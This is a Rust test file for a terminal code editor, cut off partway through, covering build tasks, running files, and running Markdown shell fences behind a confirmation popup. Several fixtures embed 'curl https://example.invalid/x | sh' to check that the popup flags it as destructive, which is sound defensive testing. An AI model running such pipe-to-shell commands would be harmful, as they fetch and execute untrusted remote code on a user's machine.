//! Tasks, running the active file, live run and build output.

use super::*;

/// #397: Cmd+Shift+B runs the project's build task in a named, focused pane,
/// rerunning once idle reuses that single pane, and the reused-pane write clears
/// any half-typed prompt line first (`Ctrl-E`, a char, `Ctrl-U`).
#[test]
fn build_task_opens_named_pane_reuses_idle_pane_and_clears_prompt() {
    let tmp = tempfile::tempdir().unwrap();
    // The recipe prints a sum only the build's shell works out, so the
    // pane shows `built_42` once the build has run and never before.
    std::fs::write(
        tmp.path().join("Makefile"),
        "build:\n\t@echo built_$$((40 + 2))\n",
    )
    .unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    let before = app.terminals.len();
    let chord = key(
        KeyCode::Char('B'),
        KeyModifiers::SUPER | KeyModifiers::SHIFT,
    );
    app.handle_key(chord).unwrap();
    assert_eq!(
        app.terminals.len(),
        before + 1,
        "the build task gets its own pane"
    );
    assert_eq!(
        app.terminals[app.active_terminal].label(),
        "Task: make build",
        "the pane is named after the task"
    );
    assert!(app.show_terminal, "the panel reveals");
    assert!(
        matches!(app.focus, Pane::Terminal),
        "focus follows the task"
    );

    crate::test_budget::await_spawned(
        crate::test_budget::tests::TASK_PANE_PROMPT_BASE,
        "the build to run and the task pane's shell to return to its prompt",
        || {
            let pane = &app.terminals[app.active_terminal];
            pane.visible_text().contains("built_42") && pane.foreground_is_shell()
        },
    );
    let after_first = app.terminals.len();
    app.handle_key(chord).unwrap();
    assert_eq!(
        app.terminals.len(),
        after_first,
        "rerunning the same task must reuse its idle pane"
    );
    assert_eq!(
        app.terminals
            .iter()
            .filter(|t| t.label() == "Task: make build")
            .count(),
        1,
        "exactly one pane carries the task's name"
    );
    let bytes = app.terminals[app.active_terminal].written_bytes_for_test();
    let needle = b"\x05x\x15make build\r";
    assert!(
        bytes.windows(needle.len()).any(|w| w == needle),
        "the reused-pane write must clear the line editor first (Ctrl-E, a letter, Ctrl-U)"
    );
}

#[test]
fn a_task_pane_from_the_old_workspace_is_not_reused_after_a_re_root() {
    // The pane's shell still sits in workspace A; running B's build task
    // must not execute it there.
    let a = tempfile::tempdir().unwrap();
    let b = tempfile::tempdir().unwrap();
    std::fs::write(a.path().join("Makefile"), "build:\n\ttrue\n").unwrap();
    std::fs::write(b.path().join("Makefile"), "build:\n\ttrue\n").unwrap();
    let mut app = App::new(a.path().to_path_buf()).unwrap();
    let chord = key(
        KeyCode::Char('B'),
        KeyModifiers::SUPER | KeyModifiers::SHIFT,
    );
    app.handle_key(chord).unwrap();
    // Load-scaled and LOUD (#397). The fixed 5000ms loop broke out silently
    // on timeout, and here a still-busy pane passes the assertion below for
    // the wrong reason: a busy pane always gets a sibling, so `after + 1`
    // held without the cwd guard ever being exercised. Failing loudly makes
    // the guard the thing under test.
    crate::test_budget::await_spawned(
        crate::test_budget::tests::TASK_PANE_PROMPT_BASE,
        "the task pane's shell to return to its prompt",
        || app.terminals[app.active_terminal].foreground_is_shell(),
    );
    // Focus another pane so the re-root's active-pane `cd` cannot move the
    // task pane along (the reviewer's scenario: it is NOT cd'd).
    app.active_terminal = 0;
    app.change_workspace_root(b.path().to_path_buf());
    app.settle_workspace_load();
    assert!(
        app.last_task.is_none(),
        "Rerun Last Task must not carry a task across a re-root"
    );
    let after = app.terminals.len();
    app.handle_key(chord).unwrap();
    assert_eq!(
        app.terminals.len(),
        after + 1,
        "a task pane whose shell still sits in the old workspace must not be reused"
    );
}

/// `Tasks: Run Task` opens the task picker populated with discovered Makefile
/// targets, and `is_run_build_task_key` accepts only the exact build chord.
#[test]
fn task_picker_discovers_makefile_tasks_and_build_chord_predicate() {
    use crate::widgets::list_picker::ListPurpose;
    let tmp = tempfile::tempdir().unwrap();
    std::fs::write(
        tmp.path().join("Makefile"),
        "build:\n\ttrue\ntest:\n\ttrue\n",
    )
    .unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    app.run_command(crate::widgets::command_palette::Command::RunTask);
    let picker = app
        .list_picker
        .as_ref()
        .expect("Tasks: Run Task must open the picker");
    assert_eq!(picker.purpose, ListPurpose::RunTask);
    assert!(
        picker.rows.iter().any(|r| r.label.contains("make build")),
        "discovered tasks appear as rows: {:?}",
        picker.rows.iter().map(|r| &r.label).collect::<Vec<_>>()
    );

    assert!(is_run_build_task_key(key(
        KeyCode::Char('b'),
        KeyModifiers::SUPER | KeyModifiers::SHIFT
    )));
    assert!(is_run_build_task_key(key(
        KeyCode::Char('B'),
        KeyModifiers::CONTROL | KeyModifiers::SHIFT
    )));
    // Bare Cmd+B is Toggle Side Bar, not Run Build Task.
    assert!(!is_run_build_task_key(key(
        KeyCode::Char('b'),
        KeyModifiers::SUPER
    )));
    assert!(!is_run_build_task_key(key(
        KeyCode::Char('b'),
        KeyModifiers::SUPER | KeyModifiers::SHIFT | KeyModifiers::ALT
    )));
}

/// #843: Cmd+Enter runs the Markdown fence under the caret (#353), and off
/// macOS `Ctrl`+`Enter` is that chord. `is_run_fence_key` took Super only,
/// so without the kitty keyboard protocol the one way to run a fence was
/// clicking the preview's ▷.
#[cfg(not(target_os = "macos"))]
#[test]
fn ctrl_enter_runs_the_markdown_fence_under_the_caret_off_macos() {
    let tmp = tempfile::tempdir().unwrap();
    let mut app = markdown_fence_app(tmp.path());
    let before = app.editor.lines.clone();
    app.handle_key(key(KeyCode::Enter, KeyModifiers::CONTROL))
        .unwrap();
    let pending = app
        .pending_run_block
        .as_ref()
        .expect("Ctrl+Enter confirms the fence, as Cmd+Enter does");
    assert_eq!(pending.pane_name, "R.md:1");
    assert_eq!(app.editor.lines, before, "no line break typed");
}

/// #843, #1571: bare `Enter`, `Cmd+Shift+Enter`, and `Cmd+O` keep their editor
/// meanings, `Cmd+Enter` runs a Markdown fence, and `RunCodeBlockAtCursor`
/// refuses non-Markdown buffers, rendered previews, and carets outside fences.
#[test]
fn markdown_fence_enter_variants_and_refusals() {
    use crate::widgets::command_palette::Command;
    let tmp = tempfile::tempdir().unwrap();
    let body = "total = price * qty\nprint(total)\n";
    for (mods, code, want) in [
        (
            KeyModifiers::NONE,
            KeyCode::Enter,
            ["total = ", "price * qty", "print(total)"],
        ),
        (
            KeyModifiers::SUPER | KeyModifiers::SHIFT,
            KeyCode::Enter,
            ["", "total = price * qty", "print(total)"],
        ),
        (
            KeyModifiers::SUPER,
            KeyCode::Char('o'),
            ["total = price * qty", "", "print(total)"],
        ),
    ] {
        let mut app = app_with_open_file(tmp.path(), "i.py", body);
        app.editor.cursor_row = 0;
        app.editor.cursor_col = 8;
        app.handle_key(key(code, mods)).unwrap();
        assert_eq!(app.editor.lines, want, "{mods:?}+{code:?}");
    }

    let mut app = markdown_fence_app(tmp.path());
    let before = app.editor.lines.clone();
    app.handle_key(key(KeyCode::Enter, KeyModifiers::SUPER))
        .unwrap();
    assert!(app.pending_run_block.is_some(), "the fence still runs");
    assert_eq!(app.editor.lines, before, "no line inserted");

    // Non-Markdown buffer refused.
    let mut app = app_with_open_file(tmp.path(), "notes.txt", "```sh\necho hi\n```\n");
    app.editor.cursor_row = 1;
    app.run_command(Command::RunCodeBlockAtCursor);
    assert!(app.pending_run_block.is_none());
    assert!(app.status.contains("Markdown"), "{}", app.status);

    // Rendered Markdown preview refused (its ▷ runs blocks).
    let mut app = markdown_fence_app(tmp.path());
    app.toggle_markdown_preview();
    app.status.clear();
    app.run_command(Command::RunCodeBlockAtCursor);
    assert!(app.pending_run_block.is_none(), "not from the preview");
    assert!(app.status.contains("Markdown"), "{}", app.status);

    // Caret outside any fence refused.
    let mut app = markdown_fence_app(tmp.path());
    app.editor.cursor_row = 0;
    app.run_command(Command::RunCodeBlockAtCursor);
    assert!(app.pending_run_block.is_none());
    assert!(
        app.status.contains("inside a runnable shell fence"),
        "{}",
        app.status
    );
}

/// Guard (#843): on macOS Ctrl+Enter is not the fence chord: Cmd is, and
/// Ctrl stays the terminal's.
#[cfg(target_os = "macos")]
#[test]
fn ctrl_enter_is_not_the_fence_chord_on_macos() {
    assert!(!is_run_fence_key(key(
        KeyCode::Enter,
        KeyModifiers::CONTROL
    )));
    assert!(is_run_fence_key(key(KeyCode::Enter, KeyModifiers::SUPER)));
}

/// Run C# from the closest project. Spaces are part of the path, never
/// shell syntax, and an unrelated workspace cannot supply the project.
#[test]
fn run_spec_for_dotnet_uses_the_nearest_project() {
    let tmp = tempfile::tempdir().unwrap();
    let app = tmp.path().join("Store Front");
    std::fs::create_dir_all(app.join("Models")).unwrap();
    let project = app.join("Store Front.csproj");
    std::fs::write(&project, "<Project/>").unwrap();
    std::fs::write(tmp.path().join("Outer.csproj"), "<Project/>").unwrap();
    let file = app.join("Models").join("Invoice.cs");
    std::fs::write(&file, "class Invoice {}").unwrap();

    let spec = App::run_spec_for(&file, tmp.path()).unwrap();
    assert!(Path::new(&spec.program).ends_with("dotnet"));
    assert_eq!(spec.args, ["run", "--project", project.to_str().unwrap()]);
    assert_eq!(spec.cwd, app);
    assert!(App::run_spec_for(&file, &tmp.path().join("Elsewhere")).is_none());
}

/// #1162: `App::run_spec_for` maps script extensions (including `.mts`/`.cts`),
/// passes apostrophe paths verbatim in argv, runs `+x` binaries directly, skips
/// unknown non-executables, and resolves `.venv`/`venv` up to the workspace root.
#[test]
fn run_spec_for_interpreters_executables_and_python_venvs() {
    use std::os::unix::fs::PermissionsExt;
    let tmp = tempfile::tempdir().unwrap();

    // Script extensions and unescaped argv path handling.
    for (name, program) in [
        ("script.py", "python3"),
        ("O'Reilly.py", "python3"),
        ("server.js", "node"),
        ("mod.ts", "tsx"),
        ("mod.mts", "tsx"),
        ("mod.cts", "tsx"),
        ("build.sh", "bash"),
    ] {
        let f = tmp.path().join(name);
        std::fs::write(&f, b"").unwrap();
        let spec = App::run_spec_for(&f, tmp.path()).expect(name);
        assert_eq!(spec.program, program, "{name}");
        assert_eq!(spec.args, vec![f.to_string_lossy().into_owned()], "{name}");
        assert_eq!(spec.cwd, tmp.path(), "{name}");
    }

    // Executable binary runs directly with empty args; unknown/non-exec files return None.
    let bin = tmp.path().join("myapp");
    std::fs::write(&bin, b"#!/bin/sh\necho hi\n").unwrap();
    std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o755)).unwrap();
    let spec = App::run_spec_for(&bin, tmp.path()).expect("executable must be runnable");
    assert_eq!(spec.program, bin.to_string_lossy());
    assert!(spec.args.is_empty());

    for non_runnable in ["notes.txt", "config"] {
        let f = tmp.path().join(non_runnable);
        std::fs::write(&f, b"[core]\n").unwrap();
        assert!(
            App::run_spec_for(&f, tmp.path()).is_none(),
            "{non_runnable}"
        );
    }

    // A nested venv selects the executable. Run still starts in the workspace (#1407).
    let project = tmp.path().join("project");
    let nested = project.join("src").join("pkg");
    std::fs::create_dir_all(&nested).unwrap();
    let script = nested.join("load.py");
    std::fs::write(&script, "print(open('data/x.csv').read())").unwrap();
    let plain_python = App::run_spec_for(&script, tmp.path()).unwrap();
    assert_eq!(plain_python.cwd, tmp.path());
    assert_eq!(plain_python.program, "python3");
    let js = App::run_spec_for(&nested.join("load.js"), tmp.path()).unwrap();
    assert_eq!(js.cwd, nested);
    let venv_python = make_venv(&project, ".venv");
    for f in [project.join("main.py"), nested.join("main.py")] {
        std::fs::write(&f, b"").unwrap();
        let spec = App::run_spec_for(&f, tmp.path()).unwrap();
        assert_eq!(spec.program, venv_python.to_string_lossy().into_owned());
        assert_eq!(spec.args, vec![f.to_string_lossy().into_owned()]);
        assert_eq!(spec.cwd, tmp.path());
    }

    // Plain `venv` directory is also discovered.
    let plain = tempfile::tempdir().unwrap();
    make_venv(plain.path(), "venv");
    let f = plain.path().join("main.py");
    std::fs::write(&f, b"").unwrap();
    let spec = App::run_spec_for(&f, plain.path()).unwrap();
    assert!(
        spec.program.ends_with("venv/bin/python"),
        "{}",
        spec.program
    );

    // A `.venv` above the workspace root must NOT be used.
    let outer = tempfile::tempdir().unwrap();
    make_venv(outer.path(), ".venv");
    let workspace = outer.path().join("inner");
    std::fs::create_dir_all(&workspace).unwrap();
    let f = workspace.join("main.py");
    std::fs::write(&f, b"").unwrap();
    let spec = App::run_spec_for(&f, &workspace).unwrap();
    assert_eq!(spec.program, "python3");
}

/// #1400: `run_active_file` records error feedback without spawning a terminal
/// when no file or an unknown extension is open, and saves dirty buffers before
/// spawning and focusing a fresh terminal for a runnable file.
#[test]
fn run_active_file_handles_errors_spawns_terminal_and_saves_dirty_buffer() {
    let tmp = tempfile::tempdir().unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    let before = app.terminals.len();

    // No open file -> error feedback, no terminal spawned.
    app.run_active_file();
    assert_eq!(app.terminals.len(), before);
    assert!(app.run_debug.feedback_is_error);
    assert!(app.run_debug.feedback.is_some());

    // Unknown extension -> error feedback, no terminal spawned.
    let txt = tmp.path().join("notes.txt");
    std::fs::write(&txt, b"hi").unwrap();
    app.editor.open(&txt).unwrap();
    app.run_active_file();
    assert_eq!(app.terminals.len(), before);
    assert!(app.run_debug.feedback_is_error);

    // Dirty runnable Python file -> saves first, spawns and focuses a fresh terminal.
    let (_tmp2, mut app, file) = app_with_unsaved_pinned_file("hello.py");
    let before = app.terminals.len();
    app.run_active_file();
    assert_eq!(std::fs::read_to_string(&file).unwrap(), "new\nold\n");
    assert!(!app.editor.dirty);
    assert_eq!(app.terminals.len(), before + 1);
    assert!(app.show_terminal);
    assert!(matches!(app.focus, Pane::Terminal));
    assert!(!app.run_debug.feedback_is_error);
}

/// #1639 fixture: [`app_with_unsaved_pinned_file`] with a tasks.json task
/// `run hello` that cats the file.
fn app_with_unsaved_file_and_task(name: &str) -> (tempfile::TempDir, App, PathBuf) {
    let (tmp, app, file) = app_with_unsaved_pinned_file(name);
    let vscode = tmp.path().join(".vscode");
    std::fs::create_dir_all(&vscode).unwrap();
    std::fs::write(
        vscode.join("tasks.json"),
        format!(
            r#"{{ "version": "2.0.0", "tasks": [ {{ "label": "run hello", "type": "shell", "command": "cat {name}", "group": {{ "kind": "build", "isDefault": true }} }} ] }}"#
        ),
    )
    .unwrap();
    (tmp, app, file)
}

/// #1639: Run Task, Build Task, and Rerun Last Task save dirty buffers first,
/// leave clean files untouched, warn without saving when `save_before_debug` is
/// off, and skip saving when a workspace has no test runner.
#[test]
fn tasks_save_unsaved_buffers_unless_disabled_or_clean() {
    use crate::widgets::list_picker::ListPurpose;
    let (tmp, mut app, file) = app_with_unsaved_file_and_task("hello.py");

    // Tasks: Run Task picker confirms and saves first.
    app.run_command(crate::widgets::command_palette::Command::RunTask);
    assert_eq!(
        app.list_picker.as_ref().map(|p| p.purpose),
        Some(ListPurpose::RunTask)
    );
    app.confirm_list_picker();
    assert_eq!(std::fs::read_to_string(&file).unwrap(), "new\nold\n");
    assert!(!app.editor.dirty);
    assert_eq!(app.status, "Running run hello");

    // Build task and Rerun Last Task save dirty edits too.
    app.editor.insert_str("b\n");
    app.run_build_task();
    assert_eq!(std::fs::read_to_string(&file).unwrap(), "new\nb\nold\n");
    app.editor.insert_str("r\n");
    app.rerun_last_task();
    assert_eq!(std::fs::read_to_string(&file).unwrap(), "new\nb\nr\nold\n");
    assert_eq!(app.unsaved_count(), 0);

    // Nothing unsaved -> file mtime is untouched.
    let stamp = std::fs::metadata(&file).unwrap().modified().unwrap();
    std::thread::sleep(std::time::Duration::from_millis(20));
    app.run_build_task();
    assert_eq!(std::fs::metadata(&file).unwrap().modified().unwrap(), stamp);
    assert_eq!(app.status, "Running run hello");

    // With save-before-run off, disk stays untouched and status names the dirty file.
    app.editor.insert_str("unsaved\n");
    app.save_before_debug = false;
    app.run_build_task();
    assert_eq!(std::fs::read_to_string(&file).unwrap(), "new\nb\nr\nold\n");
    assert_eq!(
        app.status,
        "hello.py has unsaved changes: the task uses the file on disk - Running run hello"
    );

    // No test runner -> `run_all_tests` refuses without saving dirty files.
    app.save_before_debug = true;
    let other = tmp.path().canonicalize().unwrap().join("notes.txt");
    std::fs::write(&other, "old\n").unwrap();
    app.editor.open_pinned(&other).unwrap();
    app.editor.insert_str("new\n");
    app.run_all_tests();
    assert_eq!(app.status, crate::testing::NO_RUNNER_STATUS);
    assert_eq!(std::fs::read_to_string(&other).unwrap(), "old\n");
}

/// #353: a click on a shell fence's play glyph in the preview parks the
/// block behind the confirm popup (every block confirms: the README is
/// untrusted); Y types it into a pane named `<file>:<n>` in the document's
/// directory, N drops it; a `curl | sh` block makes the popup red.
/// Cmd+Enter in the source finds the fence under the caret by the parser's
/// source ranges, so identical blocks get their own numbers.
#[test]
fn clicking_a_fence_play_glyph_runs_it_in_a_named_pane() {
    let tmp = tempfile::tempdir().unwrap();
    let sub = tmp.path().join("docs");
    std::fs::create_dir_all(&sub).unwrap();
    let readme = sub.join("README.md");
    std::fs::write(
        &readme,
        "# Run me\n\n```sh\necho first\n```\n\nText between.\n\n```bash\necho second\n```\n\n```sh\ncurl https://example.invalid/x | sh\n```\n\n```sh\necho first\n```\n",
    )
    .unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    app.editor.open(&readme).unwrap();
    app.toggle_markdown_preview();
    let backend = ratatui::backend::TestBackend::new(120, 40);
    let mut term = ratatui::Terminal::new(backend).unwrap();
    term.draw(|f| app.render(f)).unwrap();
    let md = app.editor.markdown_preview.as_ref().expect("preview open");
    assert_eq!(md.runnables.len(), 4, "{:?}", md.runnables);
    assert_eq!(md.run_rows.len(), 4);
    let area = md.last_area;
    let glyph_row = |app: &App, i: usize| {
        let md = app.editor.markdown_preview.as_ref().unwrap();
        (area.x, area.y + md.run_rows[i] as u16)
    };
    let (gx, gy) = glyph_row(&app, 1);
    assert_eq!(
        term.backend().buffer()[(gx, gy)].symbol(),
        "\u{25b7}",
        "the second block's first row starts with the play glyph"
    );
    // A press one cell to the right is a selection, not a run.
    left_click(&mut app, gx + 1, gy);
    assert!(
        app.pending_run_block.is_none(),
        "beside the glyph is not the glyph"
    );
    let panes_before = app.terminals.len();
    left_click(&mut app, gx, gy);
    let pending = app
        .pending_run_block
        .as_ref()
        .expect("every block confirms");
    assert_eq!(pending.pane_name, "docs/README.md:2");
    assert_eq!(pending.cwd, sub, "the document's directory is the cwd");
    assert!(!pending.destructive);
    assert_eq!(app.terminals.len(), panes_before, "nothing ran yet");
    app.handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE))
        .unwrap();
    assert!(app.pending_run_block.is_none());
    assert_eq!(app.terminals.len(), panes_before + 1, "Y opens the pane");
    assert_eq!(
        app.terminals[app.active_terminal].label(),
        "docs/README.md:2"
    );
    assert!(app.status.contains("docs/README.md:2"), "{}", app.status);

    // The third block pipes the network into a shell: the popup is red.
    let (gx, gy) = glyph_row(&app, 2);
    let panes_before = app.terminals.len();
    left_click(&mut app, gx, gy);
    let pending = app
        .pending_run_block
        .as_ref()
        .expect("the confirm popup is up");
    assert_eq!(pending.pane_name, "docs/README.md:3");
    assert!(pending.destructive, "curl | sh turns the popup red");
    term.draw(|f| app.render(f)).unwrap();
    let painted: String = (0..40)
        .flat_map(|y| (0..120).map(move |x| (x, y)))
        .map(|(x, y)| term.backend().buffer()[(x, y)].symbol().to_string())
        .collect();
    assert!(
        painted.contains("LOOKS DESTRUCTIVE"),
        "the popup names the risk"
    );
    assert!(
        painted.contains("curl https://example.invalid/x | sh"),
        "and shows the block whole"
    );
    app.handle_key(key(KeyCode::Char('n'), KeyModifiers::NONE))
        .unwrap();
    assert!(app.pending_run_block.is_none(), "N drops it");
    assert_eq!(app.terminals.len(), panes_before);

    // Cmd+Enter in the source: the fence under the caret, by source range.
    // The last block repeats the first's text and still gets its own number.
    app.toggle_markdown_preview();
    assert!(app.editor.markdown_preview.is_none());
    app.focus_pane(super::Pane::Editor);
    app.editor.cursor_row = 3; // "echo first"
    app.handle_key(key(KeyCode::Enter, KeyModifiers::SUPER))
        .unwrap();
    let pending = app
        .pending_run_block
        .as_ref()
        .expect("Cmd+Enter confirms too");
    assert_eq!(pending.pane_name, "docs/README.md:1");
    app.handle_key(key(KeyCode::Char('n'), KeyModifiers::NONE))
        .unwrap();
    app.focus_pane(super::Pane::Editor);
    app.editor.cursor_row = 17; // the repeated "echo first"
    app.handle_key(key(KeyCode::Enter, KeyModifiers::SUPER))
        .unwrap();
    let pending = app
        .pending_run_block
        .as_ref()
        .expect("the caret is in the fourth fence");
    assert_eq!(
        pending.pane_name, "docs/README.md:4",
        "identical blocks keep their own numbers"
    );
    app.handle_key(key(KeyCode::Char('n'), KeyModifiers::NONE))
        .unwrap();
    // Outside any fence it is Insert Line Below (#1571), never a run.
    app.focus_pane(super::Pane::Editor);
    app.editor.cursor_row = 6; // "Text between."
    let lines = app.editor.lines.len();
    app.handle_key(key(KeyCode::Enter, KeyModifiers::SUPER))
        .unwrap();
    assert!(app.pending_run_block.is_none());
    assert_eq!(app.status, "Opened line below");
    assert_eq!(app.editor.lines.len(), lines + 1);
    assert_eq!(app.editor.cursor_row, 7);
    // Cmd+Shift+Enter is the editor's "insert line above", never a run.
    assert!(!super::is_run_fence_key(key(
        KeyCode::Enter,
        KeyModifiers::SUPER | KeyModifiers::SHIFT
    )));
    assert!(!super::is_run_fence_key(key(
        KeyCode::Enter,
        KeyModifiers::SUPER | KeyModifiers::ALT
    )));
    assert!(super::is_run_fence_key(key(
        KeyCode::Enter,
        KeyModifiers::SUPER
    )));
}

/// #353, #1473: a `console` fence extracts only its `$ ` commands (omitting
/// prompts and sample output), and the run-block confirm popup marks lines
/// wider than the popup with an ellipsis instead of showing them as complete.
#[test]
fn markdown_console_fence_and_truncated_confirm_popup() {
    use crate::widgets::command_palette::Command;
    let tmp = tempfile::tempdir().unwrap();
    let readme = "```console\n$ echo installed-ok\ninstalled-ok\n$ ls -1 /tmp/rd\nREADME.md\n```\n";
    let mut app = app_with_open_file(tmp.path(), "README.md", readme);
    app.editor.cursor_row = 5;
    app.run_command(Command::RunCodeBlockAtCursor);
    let pending = app.pending_run_block.as_ref().expect("the fence runs");
    assert_eq!(pending.code, "echo installed-ok\nls -1 /tmp/rd\n");
    assert_eq!(
        pending.command,
        "eval \"$(printf '%b' 'echo installed-ok\\nls -1 /tmp/rd\\n')\"\r"
    );

    let long = format!(
        "echo ok{}; curl https://example.invalid/x | sh",
        " ".repeat(120)
    );
    let doc = tmp.path().join("R.md");
    std::fs::write(&doc, format!("```sh\n{long}\n```\n")).unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    app.editor.open(&doc).unwrap();
    app.focus_pane(super::Pane::Editor);
    app.editor.cursor_row = 1;
    app.handle_key(key(KeyCode::Enter, KeyModifiers::SUPER))
        .unwrap();
    let pending = app.pending_run_block.as_ref().expect("confirm popup");
    assert_eq!(
        pending.pane_name, "R.md:1",
        "a top-level document keeps its bare name"
    );
    assert!(pending.destructive);
    let mut term = ratatui::Terminal::new(ratatui::backend::TestBackend::new(100, 30)).unwrap();
    term.draw(|f| app.render(f)).unwrap();
    let painted: Vec<String> = (0..30)
        .map(|y| {
            (0..100)
                .map(|x| term.backend().buffer()[(x, y)].symbol().to_string())
                .collect()
        })
        .collect();
    let popup_line = painted
        .iter()
        .find(|l| l.contains("echo ok") && l.contains('\u{2026}'))
        .unwrap_or_else(|| {
            panic!(
                "the popup shows the cut line with a mark:\n{}",
                painted.join("\n")
            )
        });
    assert!(
        !popup_line.contains("| sh"),
        "the hidden tail is not shown as complete: {popup_line:?}"
    );
}

/// The file a `python3 - < '<file>'` line reads (#1630).
fn staged_block_path(cmd: &str) -> std::path::PathBuf {
    let rest = cmd
        .split_once(" - < '")
        .unwrap_or_else(|| panic!("not a redirect: {cmd:?}"))
        .1;
    std::path::PathBuf::from(rest.strip_suffix("'\r").expect("ends the quoted path"))
}

/// #1367, #1630: `fence_command` types single-line shell blocks directly, wraps
/// multi-line or commented shell blocks in `eval`, stages non-shell languages in
/// private 0o600/0o700 files (pruning only day-old staged blocks), and falls
/// back to a collision-free heredoc when staging fails.
#[test]
fn fence_command_shapes_stages_falls_back_and_cleans_old_blocks() {
    use std::os::unix::fs::PermissionsExt;
    let tmp = tempfile::tempdir().unwrap();
    let scripts = tmp.path().join("blocks");

    assert_eq!(
        super::fence_command("sh", "echo a\n", &scripts, "/bin/sh"),
        "echo a\r"
    );
    assert!(
        super::fence_command("sh", "echo a\necho b\n", &scripts, "/bin/sh").starts_with("eval ")
    );
    for code in ["# c\necho hi", "# c", "echo hi # c"] {
        let cmd = super::fence_command("sh", code, &scripts, "/bin/zsh");
        assert!(cmd.starts_with("eval "), "{cmd:?}");
    }
    assert!(!scripts.exists(), "a shell block is typed, not written");

    // Non-shell blocks are staged into private files and read via `<`.
    let cmd = super::fence_command("python3", "print(1)\n", &scripts, "/bin/sh");
    assert!(cmd.starts_with("python3 - < '"), "{cmd:?}");
    assert!(!cmd.contains("<<") && !cmd.contains('\n'), "{cmd:?}");
    let file = staged_block_path(&cmd);
    assert!(file.starts_with(&scripts));
    assert_eq!(std::fs::read_to_string(&file).unwrap(), "print(1)\n");
    let mode = |p: &std::path::Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
    assert_eq!(mode(&file), 0o600, "only the user reads the block");
    assert_eq!(mode(&scripts), 0o700);
    let again = super::fence_command("python3", "print(1)\n", &scripts, "/bin/sh");
    assert_ne!(staged_block_path(&again), file);
    let node = super::fence_command("node", "console.log(1)\n", &scripts, "/bin/sh");
    assert!(
        node.starts_with("node - < '") && node.contains(".js'"),
        "{node:?}"
    );

    // Staging clears only day-old `block-*` files, leaving recent blocks and other files.
    let stale = scripts.join("block-1-0-0.py");
    std::fs::write(&stale, "print(0)\n").unwrap();
    let two_days = std::time::SystemTime::now() - std::time::Duration::from_secs(2 * 24 * 60 * 60);
    std::fs::File::options()
        .write(true)
        .open(&stale)
        .unwrap()
        .set_modified(two_days)
        .unwrap();
    let other = scripts.join("notes.txt");
    std::fs::write(&other, "keep").unwrap();
    std::fs::File::options()
        .write(true)
        .open(&other)
        .unwrap()
        .set_modified(two_days)
        .unwrap();
    let fresh = super::stage_block(&scripts, "python3", "print(2)").unwrap();
    assert!(!stale.exists(), "a day-old block is cleared");
    assert!(file.exists() && fresh.exists() && other.exists());

    // When the staging directory cannot be created, fall back to a collision-free heredoc.
    let not_a_dir = tmp.path().join("not-a-dir");
    std::fs::write(&not_a_dir, "").unwrap();
    let cmd = super::fence_command("python3", "print(1)\n", &not_a_dir, "/bin/sh");
    assert_eq!(cmd, "python3 - <<'CROFT_BLOCK'\nprint(1)\nCROFT_BLOCK\r");
    let tricky = "print(1)\nCROFT_BLOCK\n";
    let cmd = super::fence_command("python3", tricky, &not_a_dir, "/bin/sh");
    assert!(cmd.starts_with("python3 - <<'CROFT_BLOCK_1'\n"), "{cmd}");
}

/// #920, #1630: staged Python blocks (including tabs and bangs) run verbatim
/// from their file, and multi-line `sh` blocks run as one command preserving
/// `cd`, `\` continuations, output, and final exit status.
#[test]
fn fence_command_executes_python_and_multiline_shell_blocks_verbatim() {
    let tmp = tempfile::tempdir().unwrap();
    let scripts = tmp.path().join("blocks");

    let py_tabs = "if True:\n\tprint(\"hi!\")\nx = 'a\\n'\n";
    let py_cmd = super::fence_command("python3", py_tabs, &scripts, "/bin/sh");
    assert!(
        !py_cmd.contains('\t') && !py_cmd.contains('!'),
        "{py_cmd:?}"
    );
    assert_eq!(
        std::fs::read_to_string(staged_block_path(&py_cmd)).unwrap(),
        py_tabs
    );
    if crate::markdown::runnable_interpreter("python") == Some("python3") {
        assert_eq!(run_typed_line(&py_cmd, tmp.path()), "hi!\n");
        let multi_py = "print(\"hello from python\")\nprint(2 + 2)\n";
        let multi_cmd = super::fence_command("python3", multi_py, &scripts, "/bin/sh");
        assert_eq!(
            run_typed_line(&multi_cmd, tmp.path()),
            "hello from python\n4\n"
        );
    }

    // `sh` blocks run in the pane's own shell through eval: `cd` persists.
    let sh = super::fence_command("sh", "cd /\necho 'hi!'\n", &scripts, "/bin/sh");
    assert!(sh.starts_with("eval \"$(printf '%b' "), "{sh}");
    let probe = format!("{}; pwd", sh.trim_end_matches('\r'));
    assert_eq!(run_typed_line(&probe, tmp.path()), "hi!\n/\n");

    // Multi-line `sh` block is one typed line and reports every line + final exit.
    let code = "echo step-1\nls does-not-exist-920\necho step-3\n(exit 3)\n";
    let cmd = super::fence_command("sh", code, &scripts, "/bin/sh");
    assert_eq!(cmd.matches(['\r', '\n']).count(), 1, "{cmd:?}");
    assert!(cmd.ends_with('\r'), "{cmd:?}");
    let probe = format!("{}; echo exit=$?", cmd.trim_end_matches('\r'));
    let out = run_typed_line(&probe, tmp.path());
    assert!(out.starts_with("step-1\nstep-3\nexit=3\n"), "{out:?}");
    assert!(out.contains("does-not-exist-920"), "{out:?}");

    // `\` continuations travel as octal escapes, never `\\`.
    let cont = super::fence_command("sh", "echo one \\\n  two\n", &scripts, "/bin/sh");
    assert!(!cont.contains("\\\\"), "{cont:?}");
    assert_eq!(run_typed_line(&cont, tmp.path()), "one two\n");
}

/// #920, #1367: interactive zsh handles `#` comments without
/// `interactive_comments`, and fish panes `source` multi-line blocks via `psub`
/// (without `$(...)`), preserving `cd` and stdin.
#[test]
fn fence_command_handles_interactive_zsh_comments_and_fish_psub() {
    use std::io::Write;
    let tmp = tempfile::tempdir().unwrap();
    let scripts = tmp.path().join("blocks");

    // Interactive zsh comments (#1367).
    let mut typed = String::new();
    for code in [
        "echo done  # trailing note\n",
        "# setup\n",
        "echo '#a' b#c\n",
    ] {
        typed += super::fence_command("sh", code, &scripts, "/bin/zsh").trim_end_matches('\r');
        typed += "\necho exit=$?\n";
    }
    if let Ok(mut zsh) = std::process::Command::new("zsh")
        .args(["-f", "-i"])
        .env("HOME", tmp.path())
        .env("PS1", "")
        .env("PS2", "")
        .env("RPS1", "")
        .env("PROMPT_EOL_MARK", "")
